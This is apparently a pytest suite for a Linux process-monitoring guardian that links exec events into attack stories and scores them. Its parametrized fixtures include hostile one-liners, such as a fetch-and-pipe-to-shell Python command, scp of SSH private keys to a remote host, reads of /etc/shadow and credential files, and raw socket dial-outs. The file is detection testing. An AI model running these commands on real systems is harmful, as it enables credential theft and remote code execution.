"""Small steps linked into one story: forks, detached sessions, PATH and fd facts."""
# ruff: noqa: S108 - temp paths here are fixtures being *recognized*

from __future__ import annotations

import os
import queue
import subprocess
import tempfile
import time
from dataclasses import replace
from pathlib import Path

import pytest

from aegisx_api.protect import chain as chain_module
from aegisx_api.protect.chain import _STAGE, STAGE_VI, ChainTracker, event_findings, recon_items
from aegisx_api.protect.config import ProtectConfig
from aegisx_api.protect.daemon import Guardian, Popups, read_events
from aegisx_api.protect.execstream import ExecEvent
from aegisx_api.protect.facts import capture_facts, temp_path_dirs
from aegisx_api.protect.procscan import (
    Finding,
    ProcInfo,
    _script_path,
    context_findings,
    read_proc,
)
from aegisx_api.protect.rules_extra import extra_findings


def live_facts(proc: subprocess.Popen[bytes], *argv: str) -> dict[str, object]:
    """The kernel reports an exec once it is complete; Popen may return a moment earlier."""
    ours = Path("/proc/self/cmdline").read_bytes()  # what the child shows until its exec
    for _ in range(200):
        try:
            if Path(f"/proc/{proc.pid}/cmdline").read_bytes() not in (b"", ours):
                break
        except ProcessLookupError:  # exactly between the old program and the new one
            pass
        time.sleep(0.01)
    return capture_facts(proc.pid, os.getpid(), argv)


SHELL = 4_000_000  # pids above pid_max: never a real process


def ev(pid: int, *argv: str, ppid: int = SHELL, at: float = 100.0, **facts: object) -> ExecEvent:
    return ExecEvent(pid, ppid, 1000, "/usr/bin/" + Path(argv[0]).name, argv, 0, at,
                     **facts)  # type: ignore[arg-type]


@pytest.fixture
def tracker() -> ChainTracker:
    t = ChainTracker()
    t.fork(SHELL, 1)
    t.observe(ev(SHELL, "bash", ppid=1), [])
    return t


def step(t: ChainTracker, event: ExecEvent) -> dict[str, int]:
    return {f.rule_id: f.score for f in t.observe(event, event_findings(event))}


PIPE = [Finding("CONTEXT_SCRIPT_FROM_PIPE", 40, "behavior", "x")]


def test_three_kinds_of_step_from_one_terminal_ask_the_user_once(tracker: ChainTracker) -> None:
    assert step(tracker, ev(SHELL + 1, "head", "/etc/passwd", "/etc/group")) == {}
    assert step(tracker, ev(SHELL + 2, "head", "/proc/version")) == {"CONTEXT_RECON_SWEEP": 45}
    assert step(tracker, ev(SHELL + 3, "setsid", "-f", "bash")) == {
        "CONTEXT_DETACHED": 30, "CONTEXT_CHAIN": 50}
    out = tracker.observe(ev(SHELL + 4, "bash", "/dev/fd/63"), PIPE)
    chain = [f for f in out if f.rule_id == "BEHAVIOR_CHAIN"]
    assert [f.score for f in chain] == [70]
    assert "dò thông tin máy" in chain[0].detail and "setsid" in chain[0].detail
    again = tracker.observe(ev(SHELL + 5, "bash", "/dev/fd/63"), PIPE)
    assert [f.rule_id for f in again] == ["CONTEXT_SCRIPT_FROM_PIPE"]
    fourth = step(tracker, ev(SHELL + 6, "env", "x", path_env="/tmp/.p:/usr/bin"))
    assert fourth == {"CONTEXT_PATH_TEMP": 45, "CONTEXT_CHAIN": 50}  # on record, not asked again


def test_steps_stay_linked_after_setsid_reparents_them(tracker: ChainTracker) -> None:
    """shell → setsid (exits) → bash: exec reports systemd as parent, the fork does not."""
    tracker.fork(SHELL + 1, SHELL)
    tracker.fork(SHELL + 2, SHELL + 1)
    tracker.observe(ev(SHELL + 2, "bash", "-c", "x", ppid=1), [])
    tracker.fork(SHELL + 3, SHELL + 2)
    assert tracker.origin(SHELL + 3) == SHELL


def test_unrelated_origins_and_old_steps_are_not_linked(tracker: ChainTracker) -> None:
    other = SHELL + 1000
    tracker.fork(other, 1)
    tracker.observe(ev(other, "bash", ppid=1), [])
    step(tracker, ev(SHELL + 1, "nohup", "make"))
    step(tracker, ev(other + 1, "env", "x", ppid=other, path_env="/tmp/.p:/usr/bin"))
    late = 100.0 + chain_module.WINDOW + 1
    out = tracker.observe(ev(SHELL + 2, "bash", "/dev/fd/63", at=late), PIPE)
    assert [f.rule_id for f in out] == ["CONTEXT_SCRIPT_FROM_PIPE"]


def test_two_terminals_of_one_emulator_are_two_origins() -> None:
    t = ChainTracker()
    t.fork(SHELL, 1)
    t.observe(ev(SHELL, "konsole", ppid=1), [])
    for shell in (SHELL + 1, SHELL + 2):
        t.fork(shell, SHELL)
        t.observe(ev(shell, "bash"), [])
        t.fork(shell + 100, shell)
    assert t.origin(SHELL + 101) == SHELL + 1
    assert t.origin(SHELL + 102) == SHELL + 2


def test_a_disguised_shell_does_not_break_the_link(tracker: ChainTracker) -> None:
    tracker.fork(SHELL + 1, SHELL)
    tracker.observe(ExecEvent(SHELL + 1, SHELL, 1000, "/usr/bin/bash", ("[kworker/0:1]",), 0, 1.0),
                    [])
    tracker.fork(SHELL + 2, SHELL + 1)
    assert tracker.origin(SHELL + 2) == SHELL


def test_a_chain_can_never_reach_the_automatic_pause_level() -> None:
    from aegisx_api.protect.config import ProtectConfig

    config = ProtectConfig()
    assert config.notify_threshold <= chain_module.CHAIN_SCORE < config.freeze_threshold
    assert chain_module.NOTE_SCORE < config.notify_threshold


def test_build_scripts_are_not_reconnaissance(tracker: ChainTracker) -> None:
    for i, argv in enumerate([("uname", "-s"), ("uname", "-m"), ("id", "-u"), ("hostname",),
                              ("lscpu",), ("cat", "/etc/os-release"), ("cat", "README.md")]):
        assert step(tracker, ev(SHELL + 1 + i, *argv)) == {}
    assert recon_items(("grep", "root", "/etc/passwd")) == [("/etc/passwd", "accounts")]


def test_path_with_a_temp_folder_first(tmp_path: Path, tracker: ChainTracker) -> None:
    assert temp_path_dirs("/home/u/bin:/tmp/a:/usr/bin:/tmp/late") == ["/tmp/a"]
    assert temp_path_dirs("/usr/bin:/tmp/a") == []
    first = ev(SHELL + 1, "env", "id", path_env="/tmp/.empty_x:/usr/bin")
    assert step(tracker, first) == {"CONTEXT_PATH_TEMP": 45}
    # An exported PATH is inherited by every later command: said once, not every time.
    assert step(tracker, ev(SHELL + 2, "ls", path_env="/tmp/.empty_x:/usr/bin")) == {}
    build = ev(SHELL + 3, "cc", path_env="/tmp/pip-build-env-a1/overlay/bin:/usr/bin")
    assert event_findings(build) == []


def test_path_folder_that_impersonates_a_system_command() -> None:
    """The stand-in is noticed as the program starts: it may be deleted a moment later."""
    with tempfile.TemporaryDirectory(prefix="pip-x", dir="/tmp") as folder:
        os.symlink("/usr/bin/true", f"{folder}/sudo")
        proc = subprocess.Popen(["/usr/bin/sleep", "5"],
                                env={"PATH": f"{folder}:/usr/bin"})
        try:
            facts = live_facts(proc, "sleep", "5")
        finally:
            proc.kill()
            proc.wait()
    found = event_findings(replace(ev(1, "sleep", "5"), **facts))  # type: ignore[arg-type]
    assert [(f.rule_id, f.score) for f in found] == [("PATH_SHADOWS_COMMAND", 75)]


def test_script_and_file_facts_are_read_from_the_live_process(tmp_path: Path) -> None:
    ghost = tmp_path / "ghost.sh"
    ghost.write_text("sleep 5; :\n")
    with open(ghost) as handle:
        fd = handle.fileno()
        held = capture_facts(os.getpid(), os.getpid(), ("rm", "-f", str(ghost)))
        assert held["held_deleted"] == str(ghost)
        ghost.unlink()
        proc = subprocess.Popen(["/usr/bin/bash", f"/dev/fd/{fd}"], pass_fds=(fd,),  # noqa: S603
                                env={"PATH": "/tmp/x:/usr/bin"})
    try:
        facts = live_facts(proc, "bash", f"/dev/fd/{fd}")
        assert facts["path_env"] == "/tmp/x:/usr/bin"
        assert facts["script_fd"] == f"{ghost} (deleted)"
        found = event_findings(ev(proc.pid, "bash", f"/dev/fd/{fd}",
                                  script_fd=str(facts["script_fd"])))
        assert [(f.rule_id, f.score) for f in found] == [("SCRIPT_FROM_DELETED_FILE", 70)]
        info = read_proc(proc.pid)
        assert info is not None
        assert _script_path(info) == f"/proc/{proc.pid}/fd/{fd}"  # not AegisX's own fd
    finally:
        proc.kill()
        proc.wait()
    assert capture_facts(SHELL, SHELL, ("rm", "/tmp/x")) == {}  # already gone: no error


def test_detached_runs_are_recognized() -> None:
    code = "import subprocess; subprocess.Popen(['id'], start_new_session=True)"
    assert [f.rule_id for f in event_findings(ev(1, "python3", "-c", code))] == \
        ["CONTEXT_DETACHED"]
    assert event_findings(ev(1, "python3", "-c", "print(1)")) == []


def test_rerunning_a_quiet_step_is_recorded_again(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from aegisx_api.protect import daemon
    from aegisx_api.protect.config import ProtectConfig

    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    guardian = daemon.Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(),
                               popups=daemon.Popups(enabled=False), verbose=False)

    def notes() -> int:
        return sum(e["kind"] == "process_noted" for e in daemon.read_events(100))

    for pid in (1, 2, 3):
        guardian.handle_exec(ev(SHELL + pid, "setsid", "-f", "true"))
    assert notes() == 1  # a loop does not flood the log
    monkeypatch.setattr(daemon, "NOTE_AGAIN", 0.0)
    guardian.handle_exec(ev(SHELL + 4, "setsid", "-f", "true"))
    assert notes() == 2


def _guardian(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[Guardian, list[str]]:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    popups = Popups(enabled=False)
    shown: list[str] = []

    def show(title: str, body: str, *, urgency: str = "critical", **_: object) -> bool:
        shown.append(urgency)
        return True

    monkeypatch.setattr(popups, "show", show)
    return Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[]).validate(), popups=popups,
                    verbose=False), shown


def test_weak_steps_give_a_small_notice_once_and_build_noise_none(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    guardian, shown = _guardian(tmp_path, monkeypatch)
    guardian.handle_exec(ev(SHELL + 1, "nohup", "make"))
    assert shown == []
    guardian.handle_exec(ev(SHELL + 2, "sh", ppid=SHELL + 50, stdin_pipe=True))
    guardian.handle_exec(ev(SHELL + 3, "sh", ppid=SHELL + 60, stdin_pipe=True))
    assert shown == ["low"]  # `echo … | sh`: told once, not asked


def test_a_decoded_pipeline_is_part_of_the_story(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """The shell of `… | base64 -d | sh` is judged when base64 shows up, after the shell."""
    guardian, shown = _guardian(tmp_path, monkeypatch)
    guardian.handle_exec(ev(SHELL, "bash", ppid=1))
    guardian.handle_exec(ev(SHELL + 1, "setsid", "-f", "true"))
    guardian.handle_exec(ev(SHELL + 2, "find", "/usr/bin", "-perm", "-4000"))
    guardian.handle_exec(ev(SHELL + 3, "sh"))
    guardian.handle_exec(ev(SHELL + 4, "base64", "-d"))
    story = next(iter(guardian.chain._stories.values()))
    assert set(story.stages) == {"detach", "recon", "fileless"}
    assert shown[-1] == "critical"


@pytest.mark.parametrize(("argv", "score"), [
    (["cat", "/etc/shadow"], 65),
    (["cat", "/home/u/.ssh/id_rsa"], 65),
    (["cat", "/home/u/.netrc", "/home/u/.aws/credentials"], 65),
    (["cat", "/home/u/.kube/config"], 45),
    (["awk", "NR==1{print}", "/etc/shadow"], 65),
    (["dd", "if=/etc/shadow"], 65),
    (["python3", "-c", "print(open('/etc/shadow').read())"], 65),
    (["ls", "-la", "/etc/shadow", "/etc/sudoers"], 0),
    (["python3", "-c", "import urllib.request, subprocess; c = urllib.request.urlopen('http://h/p')"
                       ".read(); subprocess.run(['/bin/sh'], input=c)"], 80),
    (["python3", "-c", "import urllib.request; print(urllib.request.urlopen('http://h/').read())"],
     0),
    (["crontab", "-"], 45),
    (["crontab", "-l"], 0),
    (["cat", "/tmp/x-itv/.ssh/id_ed25519"], 65),  # "-i" inside a folder name hides nothing
    (["scp", "/tmp/x-itv/.ssh/id_ed25519", "h:"], 85),
    (["grep", "-i", "/home/u/.netrc", "/home/u/.ssh/id_rsa"], 0),  # grep is not a reader here
    (["cat", "/home/u/.ssh/id_rsa.pub"], 0),
    (["cat", "/proc/self/environ"], 0),  # the reader's own variables, same as `env`
    (["strings", "/proc/812/environ"], 45),
    (["grep", "-a", "TOKEN", "/proc/1/environ", "/proc/2/environ", "/proc/3/environ"], 70),
    (["scp", "/home/u/.ssh/id_rsa", "h:"], 85),
    (["scp", "-i", "/home/u/.ssh/id_rsa", "report.pdf", "h:"], 0),
    (["rsync", "-e", "ssh -i /home/u/.ssh/id_ed25519", "a", "h:"], 0),
])
def test_reading_secrets(argv: list[str], score: int) -> None:
    assert max((f.score for f in extra_findings(argv, "/")), default=0) == score


@pytest.mark.parametrize(("argv", "rules"), [
    (["python3", "-c", 'import socket; s=socket.socket(); s.connect(("127.0.0.1",4444))'],
     ["CONTEXT_RAW_CONNECT"]),
    (["python3", "-c", "import socket; socket.create_connection(('10.0.0.1', 9))"],
     ["CONTEXT_RAW_CONNECT"]),
    (["node", "-e", "const net=require('net'); net.connect(9,'10.0.0.1')"],
     ["CONTEXT_RAW_CONNECT"]),
    (["python3", "-c", "import socket; print(socket.gethostname())"], []),
    (["python3", "-c", "import sqlite3; sqlite3.connect('a.db')"], []),
    (["python3", "-c", "import urllib.request as u; u.urlopen('https://example.com')"], []),
])
def test_one_liner_that_dials_out(argv: list[str], rules: list[str]) -> None:
    assert [f.rule_id for f in extra_findings(argv, "/")] == rules


def test_library_forced_in_from_a_temp_folder(tracker: ChainTracker) -> None:
    with tempfile.NamedTemporaryFile(prefix="hook", suffix=".so", dir="/tmp") as library:
        for variable, value in (("LD_PRELOAD", f"/usr/lib64/libc.so.6:{library.name}"),
                                ("LD_AUDIT", library.name)):
            # The loader prints that it cannot load an empty library, then runs sleep anyway.
            proc = subprocess.Popen(["/usr/bin/sleep", "5"], stderr=subprocess.DEVNULL,
                                    env={"PATH": "/usr/bin", variable: value})
            try:
                facts = live_facts(proc, "sleep", "5")
            finally:
                proc.kill()
                proc.wait()
            assert facts["preload"] == library.name and facts["preload_exists"] is True
    loaded = {"preload": "/tmp/hook.so", "preload_exists": True}
    assert step(tracker, ev(SHELL + 1, "ls", **loaded)) == {"PRELOAD_FROM_TEMP": 75}
    assert step(tracker, ev(SHELL + 2, "id", **loaded)) == {}  # exported: said once
    assert step(tracker, ev(SHELL + 3, "ls", preload="/tmp/none.so")) == {
        "CONTEXT_PRELOAD_TEMP": 45}


def test_hidden_script_in_a_temp_folder_asks() -> None:
    def rules(script: str) -> dict[str, int]:
        info = ProcInfo(SHELL, 1, 1000, 1, "/usr/bin/sh", ["sh", script], "/")
        return {f.rule_id: f.score for f in context_findings(info)}

    assert rules("/tmp/.hidden_test.sh") == {"PROC_SCRIPT_HIDDEN_TEMP": 65}
    assert rules("/tmp/build.sh") == {"PROC_SCRIPT_FROM_TEMP": 55}


def test_a_failing_rule_is_put_on_record(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    guardian, _shown = _guardian(tmp_path, monkeypatch)

    class Stream:
        error = None
        running = True
        events: queue.Queue[ExecEvent] = queue.Queue()

    for pid in (1, 2):
        Stream.events.put(ev(SHELL + pid, "ls"))

    def broken(_event: ExecEvent) -> None:
        raise NameError("a rule is broken")

    guardian.exec_stream = Stream()  # type: ignore[assignment]
    monkeypatch.setattr(guardian, "handle_exec", broken)
    assert guardian.drain_exec_stream() == 2  # protection goes on
    errors = [e for e in read_events(100) if e["kind"] == "internal_error"]
    assert [e["error"] for e in errors] == ["NameError: a rule is broken"]


def test_every_stage_of_a_chain_has_a_name() -> None:
    assert set(_STAGE.values()) <= set(STAGE_VI)
